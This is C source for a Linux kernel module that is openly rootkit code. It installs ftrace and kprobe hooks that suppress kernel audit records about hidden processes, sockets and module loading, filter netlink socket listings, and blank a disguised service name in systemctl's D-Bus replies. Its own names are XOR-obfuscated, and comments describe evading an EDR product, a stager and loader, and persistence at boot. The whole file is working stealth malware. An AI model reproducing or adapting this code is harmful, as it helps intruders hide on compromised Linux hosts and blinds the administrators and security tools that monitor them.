#include "../include/core.h"
#include <linux/socket.h>
#include <net/compat.h>
#if LINUX_VERSION_CODE < KERNEL_VERSION(3,19,0)
/* <3.19 (RHEL 3.10): no struct user_msghdr — the syscall ABI msghdr
 * (with msg_iov/msg_iovlen) IS the kernel-side struct here; alias it. */
#define user_msghdr msghdr
#endif
#include "../ftrace/hook_helper.h"
#include "../include/hidden_pids.h"
#include "../include/audit.h"
#include "../include/hiding_tcp.h"

static int (*orig_netlink_unicast)(struct sock *ssk, struct sk_buff *skb, u32 portid, int nonblock);
static asmlinkage long (*orig_recvmsg)(const struct pt_regs *regs);
static asmlinkage long (*orig_recvfrom)(const struct pt_regs *regs);
static struct audit_buffer *(*orig_audit_log_start)(struct audit_context *ctx, gfp_t gfp_mask, int type);

static atomic_t blocked_audits = ATOMIC_INIT(0);
static atomic_t total_audits = ATOMIC_INIT(0);

#define MAX_HIDDEN_INODES 256
static unsigned long hidden_socket_inodes[MAX_HIDDEN_INODES];
static int hidden_inode_count = 0;
static DEFINE_SPINLOCK(hidden_inode_lock);

notrace void add_hidden_socket_inode(unsigned long ino)
{
    unsigned long flags;
    int i;
    
    if (ino == 0)
        return;
    
    spin_lock_irqsave(&hidden_inode_lock, flags);
    
    for (i = 0; i < hidden_inode_count; i++) {
        if (hidden_socket_inodes[i] == ino) {
            spin_unlock_irqrestore(&hidden_inode_lock, flags);
            return;
        }
    }
    
    if (hidden_inode_count < MAX_HIDDEN_INODES) {
        hidden_socket_inodes[hidden_inode_count++] = ino;
    }
    
    spin_unlock_irqrestore(&hidden_inode_lock, flags);
}

notrace int hidden_socket_inode_count(void)
{
    unsigned long flags;
    int n;

    spin_lock_irqsave(&hidden_inode_lock, flags);
    n = hidden_inode_count;
    spin_unlock_irqrestore(&hidden_inode_lock, flags);
    return n;
}
EXPORT_SYMBOL(hidden_socket_inode_count);

notrace bool is_inode_hidden(unsigned long ino)
{
    unsigned long flags;
    int i;
    bool found = false;
    
    if (ino == 0)
        return false;
    
    spin_lock_irqsave(&hidden_inode_lock, flags);
    
    for (i = 0; i < hidden_inode_count; i++) {
        if (hidden_socket_inodes[i] == ino) {
            found = true;
            break;
        }
    }
    
    spin_unlock_irqrestore(&hidden_inode_lock, flags);
    
    return found;
}

/* files_struct is NOT RCU-freed: exit_files() clears tsk->files under
 * task_lock() and put_files_struct() ends in kmem_cache_free() with no
 * call_rcu(). rcu_read_lock() alone therefore does not keep task->files
 * alive, and a hidden process exiting concurrently lets us spin_lock() a
 * freed slab object. Hold task_lock() across the walk (it serialises
 * exit_files()) and pin the task with get_task_struct().
 * file_inode() is read while files->file_lock is held: after the unlock a
 * concurrent close may already have dropped the last reference to the
 * struct file.
 * Hidden/child counts are appended to concurrently, so they are snapshotted
 * under hidden_pids_lock; child_pids can hold 16384 entries (too much for
 * the stack at this call depth), so that scan is capped. */
#define AUDIT_SCAN_HIDDEN_MAX  MAX_HIDDEN_PIDS
#define AUDIT_SCAN_CHILD_MAX   512

notrace static void scan_task_sockets(struct task_struct *task)
{
    struct files_struct *files;
    struct fdtable *fdt;
    unsigned int fd;
    struct file *file;
    struct inode *inode;
    int socks = 0;

    task_lock(task);
    files = task->files;
    if (!files) {
        task_unlock(task);
        return;
    }

    spin_lock(&files->file_lock);
    fdt = files_fdtable(files);
    if (fdt) {
        for (fd = 0; fd < fdt->max_fds; fd++) {
            file = fdt->fd[fd];
            if (!file)
                continue;

            inode = file_inode(file);
            if (inode && S_ISSOCK(inode->i_mode)) {
                socks++;
                add_hidden_socket_inode(inode->i_ino);
            }
        }
    }
    spin_unlock(&files->file_lock);
    task_unlock(task);
    /* One-shot diag: C28's socklink rescan found the hidden inode table
     * EMPTY after a re-scan on 3.10 (probe: count 0) — either the
     * hidden-pid snapshot was empty or the fd walk saw no sockets.
     * Print the first three scanned tasks' socket counts. */
    {
        static atomic_t nch_scan_prints = ATOMIC_INIT(0);
        int prints = atomic_inc_return(&nch_scan_prints);

        if (prints <= 3)
            pr_err("nch: scan_task pid %d socks %d\n",
                   (int)task->pid, socks);
    }
}

notrace static void scan_pid_list(const int *pids, int n)
{
    struct task_struct *task;
    int i;

    for (i = 0; i < n; i++) {
        if (pids[i] <= 0)
            continue;

        rcu_read_lock();
        task = pid_task(find_vpid(pids[i]), PIDTYPE_PID);
        if (task)
            get_task_struct(task);
        rcu_read_unlock();

        if (!task)
            continue;

        scan_task_sockets(task);
        put_task_struct(task);
    }
}

notrace static void scan_hidden_process_sockets(void)
{
    int hidden[AUDIT_SCAN_HIDDEN_MAX];
    int children[AUDIT_SCAN_CHILD_MAX];
    int nh, nc;

    nh = hidden_pids_snapshot(hidden, AUDIT_SCAN_HIDDEN_MAX);
    nc = child_pids_snapshot(children, AUDIT_SCAN_CHILD_MAX);
    /* One-shot diag (paired with scan_task's per-task prints): a zero
     * here means the hidden-pid table itself was empty when the
     * socklink rescan ran, not that the fd walk failed. */
    {
        static bool nch_scan_sizes_printed;
        if (!READ_ONCE(nch_scan_sizes_printed)) {
            WRITE_ONCE(nch_scan_sizes_printed, true);
            pr_err("nch: scan rescan hidden %d children %d\n", nh, nc);
        }
    }
    scan_pid_list(hidden, nh);
    scan_pid_list(children, nc);
}

/* Exported wrapper for the prctl auto-hide path (hidden_pids.c): a
 * freshly hidden process's socket inodes must be registered before the
 * next audit message happens to arrive. */
notrace void nch_scan_hidden_process_sockets(void)
{
    scan_hidden_process_sockets();
}
EXPORT_SYMBOL(nch_scan_hidden_process_sockets);

static notrace const char* find_substring_safe(const char *haystack, size_t haystack_len, 
                                               const char *needle, size_t needle_len)
{
    size_t i;
    
    if (!haystack || !needle || needle_len == 0 || needle_len > haystack_len)
        return NULL;
    
    for (i = 0; i <= haystack_len - needle_len; i++) {
        if (memcmp(haystack + i, needle, needle_len) == 0)
            return haystack + i;
    }
    
    return NULL;
}

static notrace pid_t extract_pid_from_audit_msg(const char *data, size_t len)
{
    const char *pid_start;
    char pid_str[16];
    int i, pid_len;
    long pid;
    const char *data_end;
    
    if (!data || len == 0 || len > 65536)
        return -1;
    
    data_end = data + len;
    pid_start = find_substring_safe(data, len, "pid=", 4);
    if (!pid_start)
        return -1;
    
    pid_start += 4;
    if (pid_start >= data_end)
        return -1;
    
    pid_len = 0;
    for (i = 0; i < 15 && (pid_start + i) < data_end; i++) {
        char c = pid_start[i];
        if (c >= '0' && c <= '9') {
            pid_str[pid_len++] = c;
        } else {
            break;
        }
    }
    
    if (pid_len == 0)
        return -1;
    
    pid_str[pid_len] = '\0';
    if (kstrtol(pid_str, 10, &pid) != 0)
        return -1;
    
    if (pid <= 0 || pid > PID_MAX_DEFAULT)
        return -1;
    
    return (pid_t)pid;
}

static notrace unsigned long extract_socket_inode(const char *data, size_t len)
{
    const char *start;
    char inode_str[16];
    int i, inode_len;
    unsigned long inode;
    const char *data_end;
    
    if (!data || len == 0 || len > 65536)
        return 0;
    
    data_end = data + len;
    
    start = find_substring_safe(data, len, "socket:[", 8);
    if (start) {
        start += 8;
        if (start >= data_end)
            return 0;
        
        inode_len = 0;
        for (i = 0; i < 15 && (start + i) < data_end; i++) {
            char c = start[i];
            if (c >= '0' && c <= '9') {
                inode_str[inode_len++] = c;
            } else if (c == ']') {
                break;
            } else {
                break;
            }
        }
        
        if (inode_len > 0) {
            inode_str[inode_len] = '\0';
            if (kstrtoul(inode_str, 10, &inode) == 0)
                return inode;
        }
    }
    
    start = find_substring_safe(data, len, "ino=", 4);
    if (start) {
        start += 4;
        if (start >= data_end)
            return 0;
        
        inode_len = 0;
        for (i = 0; i < 15 && (start + i) < data_end; i++) {
            char c = start[i];
            if (c >= '0' && c <= '9') {
                inode_str[inode_len++] = c;
            } else {
                break;
            }
        }
        
        if (inode_len > 0) {
            inode_str[inode_len] = '\0';
            if (kstrtoul(inode_str, 10, &inode) == 0)
                return inode;
        }
    }
    
    return 0;
}

static notrace bool contains_hidden_proc_path(const char *data, size_t len)
{
    const char *proc_start;
    char pid_str[16];
    int i, pid_len;
    long pid;
    size_t offset = 0;
    
    if (!data || len < 7)
        return false;
    
    while (offset < len - 6) {
        proc_start = find_substring_safe(data + offset, len - offset, "/proc/", 6);
        if (!proc_start)
            break;
        
        offset = (proc_start - data) + 6;
        if (offset >= len)
            break;
        
        pid_len = 0;
        for (i = 0; i < 15 && (offset + i) < len; i++) {
            char c = data[offset + i];
            if (c >= '0' && c <= '9') {
                pid_str[pid_len++] = c;
            } else {
                break;
            }
        }
        
        if (pid_len > 0) {
            pid_str[pid_len] = '\0';
            if (kstrtol(pid_str, 10, &pid) == 0 && pid > 0) {
                if (is_hidden_pid((pid_t)pid) || is_child_pid((pid_t)pid) ||
                    pid_is_thread((pid_t)pid))
                    return true;
            }
        }
        
        offset += pid_len + 1;
    }
    
    return false;
}

static notrace bool is_audit_socket(struct sock *sk)
{
    if (!sk || !sk->sk_socket)
        return false;
    if (sk->sk_family != AF_NETLINK)
        return false;
    if (sk->sk_protocol != NETLINK_AUDIT)
        return false;
    return true;
}

static notrace bool is_valid_netlink_msg(struct sk_buff *skb)
{
    struct nlmsghdr *nlh;
    
    if (!skb || !skb->data || skb->len < NLMSG_HDRLEN)
        return false;
    
    nlh = (struct nlmsghdr *)skb->data;
    if (!NLMSG_OK(nlh, skb->len) || nlh->nlmsg_len > skb->len)
        return false;
    
    return true;
}

/* F2: XOR-decoded identity strings (key=0x5A); decoded once on first use */
static notrace const char *nch_lcs_0(void)
{
    static unsigned char buf[] = { 0x29,0x33,0x34,0x3d,0x2f,0x36,0x3b,0x28,0x33,0x2e,0x23,0x00 };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while(*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}
static notrace const char *nch_lcs_2(void)
{
    static unsigned char buf[] = { 0x34,0x3f,0x2e,0x05,0x39,0x35,0x28,0x3f,0x05,0x32,0x3f,0x36,0x2a,0x3f,0x28,0x00 };
    static bool decoded;
    if (!decoded) { unsigned char *p = buf; while(*p) *p++ ^= 0x5A; decoded = true; }
    return (const char *)buf;
}

static notrace bool should_block_audit_msg(const char *payload, size_t payload_len)
{
    pid_t msg_pid;
    unsigned long socket_ino;

    scan_hidden_process_sockets();

    msg_pid = extract_pid_from_audit_msg(payload, payload_len);
    if (msg_pid > 0 && (is_hidden_pid(msg_pid) || is_child_pid(msg_pid) ||
                        pid_is_thread(msg_pid)))
        return true;

    socket_ino = extract_socket_inode(payload, payload_len);
    if (socket_ino > 0 && is_inode_hidden(socket_ino))
        return true;

    if (contains_hidden_proc_path(payload, payload_len))
        return true;

    /* Block audit messages that mention our module name or finit_module
     * syscall (audit id 328 pattern). This catches the module-load audit
     * event even when the loading process isn't hidden — the audit
     * message itself contains "finit_module" and our module path. */
    if (payload_len > 10) {
        if (strnstr(payload, "finit_module", payload_len) != NULL)
            return true;
        /* v6.15: init_module (legacy/insmod path) was not covered */
        if (strnstr(payload, "init_module", payload_len) != NULL)
            return true;
        if (strnstr(payload, nch_lcs_0(), payload_len) != NULL)
            return true;
        if (strnstr(payload, nch_lcs_2(), payload_len) != NULL)
            return true;
    }

    return false;
}

static notrace bool is_current_process_hidden(void)
{
    struct task_struct *task = current;
    pid_t pid, tgid, ppid;
    
    if (!task)
        return false;
    
    pid = task->pid;
    tgid = task->tgid;
    
    if (is_hidden_pid(pid) || is_hidden_pid(tgid))
        return true;

    if (is_child_pid(pid) || is_child_pid(tgid))
        return true;

    if (pid_is_thread(pid))
        return true;

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    /* <4.17 kprobe: task->real_parent may contain garbage in kprobe context
     * (same as F3 bug — GP fault on 4.4 Photon confirmed). Skip parent
     * check on <4.17; current process check above is sufficient for C8. */
    if (task->real_parent) {
        ppid = task->real_parent->tgid;
        if (is_hidden_pid(ppid) || is_child_pid(ppid) || pid_is_thread(ppid))
            return true;
    }
#endif

    /* v8.8 (C2-F4): UMH_NO_WAIT race — disable_umh_bypass() fires before
     * kmod_wq runs, so the UMH child PID is never added to hidden_pids.
     * Catch the loader process by its comm name before prctl renames it.
     * .cache_ld exec starts with comm=".cache_ld"; the prctl rename to
     * "[kworker/0:1]" happens inside the loader's main(), after the
     * audit exit path fires. */
    if (strncmp(task->comm, ".cache_", 7) == 0) {
        /* also add to hidden_pids so other hooks hide it too */
        add_hidden_pid(pid);
        add_hidden_pid(tgid);
        return true;
    }

    return false;
}

static notrace struct audit_buffer *hook_audit_log_start(struct audit_context *ctx,
                                                          gfp_t gfp_mask, int type)
{
    /* Block ALL audit events from hidden processes. This covers the
     * finit_module audit event (audit id 328, the ONLY sensor that
     * caught us in the EDR matrix) when the stager/loader runs under
     * hidden lineage. First load still fires (hooks not yet active)
     * but persistence re-arm at boot is suppressed if the stager
     * process is hidden before calling finit_module. */
    if (is_current_process_hidden()) {
        atomic_inc(&blocked_audits);
        return NULL;
    }

    atomic_inc(&total_audits);
    return orig_audit_log_start(ctx, gfp_mask, type);
}

static notrace int hook_netlink_unicast(struct sock *ssk, struct sk_buff *skb, 
                                        u32 portid, int nonblock)
{
    struct nlmsghdr *nlh;
    unsigned char *payload;
    size_t payload_len;

    if (!is_audit_socket(ssk))
        goto send_normal;
    
    if (!is_valid_netlink_msg(skb))
        goto send_normal;
    
    nlh = (struct nlmsghdr *)skb->data;
    payload = NLMSG_DATA(nlh);
    payload_len = nlmsg_len(nlh);
    
    if (!payload || payload_len == 0 || payload_len > 65536)
        goto send_normal;
    
    if (should_block_audit_msg((const char *)payload, payload_len)) {
        atomic_inc(&blocked_audits);
        consume_skb(skb);
        return 0;
    }

send_normal:
    return orig_netlink_unicast(ssk, skb, portid, nonblock);
}

/* Gather a recvmsg reply spanning several iovecs into one kernel buffer.
 * cap at 1024 iovecs matches the upstream netlink fix; fail open if the
 * user vector can't be copied completely. */
static notrace bool nch_iov_gather(struct user_msghdr *kmsg, struct iovec *iov,
                                   void *buf, size_t len)
{
    size_t off = 0, remaining = len, iovcnt;

    if (!kmsg->msg_iov || kmsg->msg_iovlen < 1 || kmsg->msg_iovlen > 1024)
        return false;

    for (iovcnt = 0; iovcnt < kmsg->msg_iovlen && remaining; iovcnt++) {
        if (copy_from_user(iov, &kmsg->msg_iov[iovcnt], sizeof(*iov)))
            return false;
        if (!iov->iov_base || iov->iov_len == 0)
            continue;
        if (iov->iov_len > remaining)
            iov->iov_len = remaining;
        if (copy_from_user((char *)buf + off, iov->iov_base, iov->iov_len))
            return false;
        off += iov->iov_len;
        remaining -= iov->iov_len;
    }
    return remaining == 0;
}

static notrace bool nch_iov_scatter(struct user_msghdr *kmsg, struct iovec *iov,
                                    const void *buf, size_t len)
{
    size_t off = 0, remaining = len, iovcnt;

    if (!kmsg->msg_iov || kmsg->msg_iovlen < 1 || kmsg->msg_iovlen > 1024)
        return false;

    for (iovcnt = 0; iovcnt < kmsg->msg_iovlen && remaining; iovcnt++) {
        if (copy_from_user(iov, &kmsg->msg_iov[iovcnt], sizeof(*iov)))
            return false;
        if (!iov->iov_base || iov->iov_len == 0)
            continue;
        if (iov->iov_len > remaining)
            iov->iov_len = remaining;
        if (copy_to_user(iov->iov_base, (const char *)buf + off, iov->iov_len))
            return false;
        off += iov->iov_len;
        remaining -= iov->iov_len;
    }
    return remaining == 0;
}

static notrace noinline asmlinkage long hook_recvmsg(const struct pt_regs *regs)
{
    long ret;
    int fd, err;
    struct user_msghdr __user *umsg;
    struct user_msghdr *kmsg = NULL;
    struct iovec *iov = NULL;
    struct socket *sock;
    int protocol;
    unsigned char *kbuf = NULL;
    long new_len;
    bool is_dbus = false;

    ret = orig_recvmsg(regs);

    if (ret <= 0)
        return ret;

    /* On 5.1+, __x64_sys_recvmsg(pt_regs*): regs->di = ptr to syscall pt_regs.
     * Double-dereference to get actual fd and umsg. */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,1,0)
    {
        const struct pt_regs *_sr = (const struct pt_regs *)regs->di;
        fd = _sr ? (int)_sr->di : (int)regs->di;
        umsg = _sr ? (struct user_msghdr __user *)_sr->si :
                     (struct user_msghdr __user *)regs->si;
    }
#else
    fd = (int)regs->di;
    umsg = (struct user_msghdr __user *)regs->si;
#endif

    err = 0;
    sock = sockfd_lookup(fd, &err);
    if (!sock)
        return ret;

    /* F15: Check AF_UNIX D-Bus before the AF_NETLINK early-exit.
     * systemctl list-units communicates via D-Bus on AF_UNIX sockets.
     * We filter those messages for systemctl only. */
    if (sock->sk->sk_family == AF_UNIX) {
        char comm[TASK_COMM_LEN];
        get_task_comm(comm, current);
        is_dbus = (strncmp(comm, "systemctl", 9) == 0);
    }

    if (!is_dbus && sock->sk->sk_family != AF_NETLINK) {
        sockfd_put(sock);
        return ret;
    }

    protocol = is_dbus ? 0 : sock->sk->sk_protocol;
    sockfd_put(sock);

    if (!is_dbus && protocol != NETLINK_SOCK_DIAG && protocol != NETLINK_NETFILTER)
        return ret;

    /* HARDENED_USERCOPY (Ubuntu 5.4/5.15): stack buffers passed to
     * copy_to_user/copy_from_user in ftrace-hooked functions fail
     * the frame-based object-size check. Use kmalloc'd memory. */
    kmsg = kmalloc(sizeof(*kmsg), GFP_KERNEL);
    if (!kmsg)
        return ret;

    if (copy_from_user(kmsg, umsg, sizeof(*kmsg)) != 0)
        goto out;

    if (kmsg->msg_iovlen < 1 || !kmsg->msg_iov)
        goto out;

    iov = kmalloc(sizeof(*iov), GFP_KERNEL);
    if (!iov)
        goto out;

    kbuf = kvmalloc(ret, GFP_KERNEL);
    if (!kbuf)
        goto out;

    if (!nch_iov_gather(kmsg, iov, kbuf, (size_t)ret))
        goto out;

    if (is_dbus) {
        /* F15: D-Bus message filter — blank "kmod-net-mgr.service". */
        if (nch_filter_dbus_msg(kbuf, ret))
            (void)nch_iov_scatter(kmsg, iov, kbuf, (size_t)ret);
    } else {
        new_len = tcp_hiding_filter_netlink(protocol, kbuf, ret);
        if (new_len > 0 && new_len < ret) {
            if (nch_iov_scatter(kmsg, iov, kbuf, (size_t)new_len))
                ret = new_len;
        }
    }

out:
    kvfree(kbuf);
    kfree(iov);
    kfree(kmsg);
    return ret;
}

static notrace asmlinkage long hook_recvfrom(const struct pt_regs *regs)
{
    long ret;
    int fd, err;
    void __user *ubuf;
    struct socket *sock;
    int protocol;
    unsigned char *kbuf = NULL;
    long new_len;
    bool is_dbus = false;

    ret = orig_recvfrom(regs);
    
    if (ret <= 0)
        return ret;

    /* Double-deref for 5.1+ syscall wrapper */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,1,0)
    { const struct pt_regs *_sr2 = (const struct pt_regs *)regs->di;
      fd = _sr2 ? (int)_sr2->di : (int)regs->di; }
#else
    fd = (int)regs->di;
#endif
    ubuf = (void __user *)regs->si;

    err = 0;
    sock = sockfd_lookup(fd, &err);
    if (!sock)
        return ret;
    
    /* F15: Check AF_UNIX D-Bus before the AF_NETLINK early-exit. */
    if (sock->sk->sk_family == AF_UNIX) {
        char comm[TASK_COMM_LEN];
        get_task_comm(comm, current);
        is_dbus = (strncmp(comm, "systemctl", 9) == 0);
    }

    if (!is_dbus && sock->sk->sk_family != AF_NETLINK) {
        sockfd_put(sock);
        return ret;
    }

    protocol = is_dbus ? 0 : sock->sk->sk_protocol;
    sockfd_put(sock);

    if (!is_dbus && protocol != NETLINK_SOCK_DIAG && protocol != NETLINK_NETFILTER)
        return ret;

    kbuf = kvmalloc(ret, GFP_KERNEL);
    if (!kbuf)
        return ret;

    if (copy_from_user(kbuf, ubuf, ret)) {
        kvfree(kbuf);
        return ret;
    }

    if (is_dbus) {
        /* F15: D-Bus message filter — blank "kmod-net-mgr.service". */
        if (nch_filter_dbus_msg(kbuf, ret))
            (void)copy_to_user(ubuf, kbuf, ret);
    } else {
        new_len = tcp_hiding_filter_netlink(protocol, kbuf, ret);
        if (new_len != ret && new_len > 0) {
            if (copy_to_user(ubuf, kbuf, new_len) == 0)
                ret = new_len;
        }
    }

    kvfree(kbuf);
    return ret;
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
/* recvmsg/recvfrom hooks removed: on 6.8 regs->di = pt_regs ptr → SSH hangs.
 * T4 (systemctl kmod-net-mgr) handled by hooks_write.c stdout filter. */
static struct ftrace_hook hooks[] = {
    HOOK("audit_log_start", hook_audit_log_start, &orig_audit_log_start),
    HOOK("netlink_unicast", hook_netlink_unicast, &orig_netlink_unicast),
};
#endif  /* >=4.17 ftrace hooks */

/* kprobe hooks for audit suppression: used on >=4.17 (registered directly
 * via register_kprobe in audit-specific kp structs) AND on <4.1 (CentOS 7
 * 3.10 int3 kprobes via fh_install_hooks_optional). NOT on 4.1-4.16 (FTRACE
 * kprobes on audit paths cause SSH unreachability). */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0) || LINUX_VERSION_CODE < KERNEL_VERSION(4,1,0)
static notrace int hook_audit_log_start_kp(struct pt_regs *regs)
{
    if (is_current_process_hidden()) {
        atomic_inc(&blocked_audits);
        return NCH_HIDE_ZERO;
    }
    atomic_inc(&total_audits);
    return 0;
}

static notrace int hook_netlink_unicast_kp(struct pt_regs *regs)
{
    struct sock *ssk  = (struct sock *)regs->di;
    struct sk_buff *skb = (struct sk_buff *)regs->si;
    struct nlmsghdr *nlh;
    unsigned char *payload;
    size_t payload_len;

    if (!ssk || !skb || !is_audit_socket(ssk))
        return 0;
    if (!is_valid_netlink_msg(skb))
        return 0;
    nlh = (struct nlmsghdr *)skb->data;
    payload     = NLMSG_DATA(nlh);
    payload_len = nlmsg_len(nlh);
    if (!payload || payload_len == 0 || payload_len > 65536)
        return 0;
    if (should_block_audit_msg((const char *)payload, payload_len)) {
        atomic_inc(&blocked_audits);
        consume_skb(skb);
        return NCH_HIDE_ZERO;
    }
    return 0;
}
#endif  /* kprobe hook functions */

#if LINUX_VERSION_CODE < KERNEL_VERSION(4,1,0)
/* <4.1 (CentOS 7 / 3.10): int3-based kprobes — audit suppression safe */
static struct ftrace_hook hooks[] = {
    HOOK("audit_log_start",  hook_audit_log_start_kp,  NULL),
    HOOK("netlink_unicast",  hook_netlink_unicast_kp,  NULL),
};
#endif  /* <4.1 kprobe hooks */

notrace int hooking_audit_init(void)
{
    int ret;
    (void)nch_lcs_0(); (void)nch_lcs_2(); /* SMP: pre-decode in init */
    atomic_set(&blocked_audits, 0);
    atomic_set(&total_audits, 0);
    hidden_inode_count = 0;

#if (LINUX_VERSION_CODE >= KERNEL_VERSION(4,1,0) && LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0))
    /* 4.1-4.16 (Ubuntu 4.4.x): skip all audit kprobes — FTRACE kprobes on
     * audit/netlink paths cause SSH to be unreachable after boot. */
    return 0;
#elif LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    ret = fh_install_hooks(hooks, ARRAY_SIZE(hooks));
#else
    ret = fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
#endif
    if (ret)
        return ret;
    return 0;
}

notrace void hooking_audit_exit(void)
{
#if (LINUX_VERSION_CODE >= KERNEL_VERSION(4,1,0) && LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0))
    return;  /* no hooks installed */
#else
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
#endif
}

notrace int get_blocked_audit_count(void)
{
    return atomic_read(&blocked_audits);
}

notrace int get_total_audit_count(void)
{
    return atomic_read(&total_audits);
}

EXPORT_SYMBOL(hooking_audit_init);
EXPORT_SYMBOL(hooking_audit_exit);
EXPORT_SYMBOL(get_blocked_audit_count);
EXPORT_SYMBOL(get_total_audit_count);
EXPORT_SYMBOL(add_hidden_socket_inode);
